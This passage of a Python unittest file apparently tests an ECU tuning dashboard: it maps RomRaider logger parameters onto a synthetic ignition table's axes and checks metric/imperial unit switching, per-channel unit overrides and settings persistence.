                self.assertEqual(ctrl.catalog.unit_for("ssm:P2"), "degF")
                self.assertEqual(ctrl.catalog.unit_for("ssm:P7"), "psi")
                self.assertEqual(ctrl.catalog.unit_for("ssm:P24"), "psi")
                self.assertEqual(ctrl.catalog.unit_for("ssm:P25"), "psig")
                p2_val = ctrl.metric_value("ssm:P2")
                p7_val = ctrl.metric_value("ssm:P7")
                p24_val = ctrl.metric_value("ssm:P24")
                p25_val = ctrl.metric_value("ssm:P25")
                assert isinstance(p2_val, float) and isinstance(p7_val, float)
                assert isinstance(p24_val, float) and isinstance(p25_val, float)
                self.assertAlmostEqual(p2_val, 212.0, places=2)
                self.assertAlmostEqual(p7_val, 14.6959, places=2)
                self.assertAlmostEqual(p24_val, 14.6959, places=2)
                self.assertAlmostEqual(p25_val, 0.0, places=3)
            finally:
                ctrl.close(timeout=2.0)


class UnitsAndTrackerIntegrationTests(unittest.TestCase):
    def test_logger_xml_catalog_rom_tracker_logparam_and_metric_imperial_switching(self) -> None:
        # Build a tiny ROM definition whose 3D map axes use RomRaider logparam IDs:
        # X axis = P8 (RPM), Y axis = P2 (Coolant Temp in degF breakpoints!).
        rom_bytes = bytearray(0x200)
        # X breakpoints: 1000, 2000, 4000 RPM (uint16 big-endian at 0x10)
        struct.pack_into(">HHH", rom_bytes, 0x10, 1000, 2000, 4000)
        # Y breakpoints: 32 degF (0 C), 122 degF (50 C), 212 degF (100 C) (uint16 at 0x20)
        struct.pack_into(">HHH", rom_bytes, 0x20, 32, 122, 212)
        # 3x3 table data at 0x30 (values 10..90)
        for idx in range(9):
            rom_bytes[0x30 + idx] = (idx + 1) * 10

        tbl = TableDef(
            id="ign_table",
            type="3D",
            name="Base Ignition",
            category="Ignition",
            description="Test ignition map",
            address=0x30,
            storage_type="uint8",
            endian="big",
            size_x=3,
            size_y=3,
            scaling=ScalingDef(units="degBTDC", expression="x", to_raw="x", format="0.0"),
            x_axis=AxisDef(
                kind="rom",
                name="Engine Speed",
                address=0x10,
                storage_type="uint16",
                endian="big",
                length=3,
                scaling=ScalingDef(units="RPM", expression="x", to_raw="x", format="0"),
                static_values=None,
                logparam="P8",
            ),
            y_axis=AxisDef(
                kind="rom",
                name="Coolant Temp",
                address=0x20,
                storage_type="uint16",
                endian="big",
                length=3,
                scaling=ScalingDef(units="degF", expression="x", to_raw="x", format="0.0"),
                static_values=None,
                logparam="P2",
            ),
        )
        rom_def = RomDefinition(
            rom_id=RomIdDef(
                xmlid="TEST01",
                internal_id_address=0,
                internal_id_string="TEST01",
                ecu_id="4B12784007",
            ),
            checksum_layout=None,
            tables=(tbl,),
        )
        session = RomSession(rom_def, bytes(rom_bytes), source_path=Path("test.bin"))

        with tempfile.TemporaryDirectory() as td:
            settings_path = Path(td) / "settings.json"
            ctrl = DashboardController(settings_path=settings_path)
            try:
                # Load RomRaider logger.xml into controller -> P*/E*/S* appear in ChannelCatalog.
                defn = RomRaiderLoggerXmlProvider().load_bytes(SAMPLE_LOGGER_XML)
                ctrl.load_logger_xml(defn, ecu_id="4B12784007")
                assert ctrl.catalog is not None
                self.assertIsNotNone(ctrl.catalog.get("ssm:P8"))
                self.assertIsNotNone(ctrl.catalog.get("ssm:P2"))
                self.assertIsNotNone(ctrl.catalog.get("ssm:E2"))
                self.assertIsNotNone(ctrl.catalog.get("ssm:S10"))
                self.assertEqual(ctrl.catalog.resolve_key("P8"), "ssm:P8")
                self.assertEqual(ctrl.catalog.resolve_key("E2"), "ssm:E2")

                # Attach RomLiveTracker to controller: logparam P8 / P2 bind directly!
                tracker = RomLiveTracker(session)
                tracker.attach_controller(ctrl)
                tracker.watch_table("ign_table")
                binding = tracker.binding_for("ign_table")
                self.assertEqual(binding.x_channel, "P8")
                self.assertEqual(binding.y_channel, "P2")

                # Ingest Metric samples: P8=2000 RPM (col 1), P2=50 degC (122 degF -> row 1).
                from nulz.protocols import ProtocolSample

                ctrl.ingest_protocol_sample(
                    ProtocolSample(
                        protocol_id="ssm",
                        timestamp=1.0,
                        values={"ssm:P8": 2000.0, "ssm:P2": 50.0, "ssm:P9": 100.0},
                        logparam_values={"P8": 2000.0, "P2": 50.0, "P9": 100.0},
                    ),
                    now=1.0,
                )
                ctrl.ingest_protocol_sample(
                    ProtocolSample(
                        protocol_id="ssm",
                        timestamp=1.1,
                        values={"ssm:P8": 2000.0, "ssm:P2": 100.0, "ssm:P9": 160.9344},
                        logparam_values={"P8": 2000.0, "P2": 100.0, "P9": 160.9344},
                    ),
                    now=1.1,
                )

                # RomLiveTracker converts 100 degC -> 212 degF and lands on (row=2, col=1).
                st = tracker.state_for("ign_table")
                self.assertEqual(st.active_c, 1)
                self.assertEqual(st.active_r, 2)
                self.assertAlmostEqual(st.y_val or 0.0, 212.0, places=1)

                # Metric mode readouts & plot series.
                self.assertEqual(ctrl.catalog.unit_for("ssm:P2"), "degC")
                self.assertEqual(ctrl.catalog.unit_for("ssm:P9"), "km/h")
                p2_metric = ctrl.metric_value("ssm:P2")
                p9_metric = ctrl.metric_value("ssm:P9")
                assert isinstance(p2_metric, float) and isinstance(p9_metric, float)
                self.assertAlmostEqual(p2_metric, 100.0, places=2)
                self.assertAlmostEqual(p9_metric, 160.9344, places=2)
                win_m = ctrl.series_window(("ssm:P2", "ssm:P9"), window_seconds=10.0)
                self.assertAlmostEqual(win_m.series["ssm:P2"][-1] or 0.0, 100.0, places=2)

                # Switch globally to Imperial: catalog, metrics, series, sparklines, and stats flip.
                ctrl.set_unit_system("imperial")
                assert ctrl.catalog is not None
                self.assertEqual(ctrl.catalog.unit_for("ssm:P2"), "degF")
                self.assertEqual(ctrl.catalog.unit_for("ssm:P9"), "mph")
                self.assertEqual(ctrl.catalog.unit_for("coolant_temp_c"), "degF")
                self.assertEqual(ctrl.catalog.unit_for("vehicle_speed_kmh"), "mph")
                p2_imp = ctrl.metric_value("ssm:P2")
                p9_imp = ctrl.metric_value("ssm:P9")
                assert isinstance(p2_imp, float) and isinstance(p9_imp, float)
                self.assertAlmostEqual(p2_imp, 212.0, places=2)
                self.assertAlmostEqual(p9_imp, 100.0, places=2)

                win_i = ctrl.series_window(("ssm:P2", "ssm:P9"), window_seconds=10.0)
                self.assertAlmostEqual(win_i.series["ssm:P2"][0] or 0.0, 122.0, places=1)
                self.assertAlmostEqual(win_i.series["ssm:P2"][-1] or 0.0, 212.0, places=1)
                self.assertAlmostEqual(win_i.series["ssm:P9"][-1] or 0.0, 100.0, places=1)
                sparks_i = ctrl.sparkline_windows(("ssm:P2",), window_seconds=10.0)
                self.assertAlmostEqual(sparks_i["ssm:P2"].values[-1] or 0.0, 212.0, places=1)
                stats_i = ctrl.range_stats(("ssm:P2",), window_seconds=10.0)
                self.assertAlmostEqual(stats_i["ssm:P2"].minimum or 0.0, 122.0, places=1)
                self.assertAlmostEqual(stats_i["ssm:P2"].maximum or 0.0, 212.0, places=1)

                # Per-channel override: keep ssm:P2 in degC while global remains Imperial!
                ctrl.set_channel_unit("ssm:P2", "degC")
                assert ctrl.catalog is not None
                self.assertEqual(ctrl.catalog.unit_for("ssm:P2"), "degC")
                p2_override = ctrl.metric_value("ssm:P2")
                p9_override = ctrl.metric_value("ssm:P9")
                assert isinstance(p2_override, float) and isinstance(p9_override, float)
                self.assertAlmostEqual(p2_override, 100.0, places=2)
                self.assertEqual(ctrl.catalog.unit_for("ssm:P9"), "mph")
                self.assertAlmostEqual(p9_override, 100.0, places=2)

                # Verify RomLiveTracker still tracks identically after unit_system switches.
                ctrl.ingest_protocol_sample(
                    ProtocolSample(
                        protocol_id="ssm",
                        timestamp=1.2,
                        values={"ssm:P8": 4000.0, "ssm:P2": 0.0},
                        logparam_values={"P8": 4000.0, "P2": 0.0},
                    ),
                    now=1.2,
                )
                self.assertEqual(st.active_c, 2)
                self.assertEqual(st.active_r, 0)
                self.assertAlmostEqual(st.y_val or 0.0, 32.0, places=1)

                # Settings persistence round-trip preserves unit_system and channel_units.
                ctrl.wait_background(2.0)
                loaded = dashboard_settings.load(settings_path)
                self.assertEqual(loaded.unit_system, "imperial")
                self.assertEqual(loaded.channel_units.get("ssm:P2"), "degC")
            finally:
                ctrl.close(timeout=2.0)


if __name__ == "__main__":
    unittest.main()
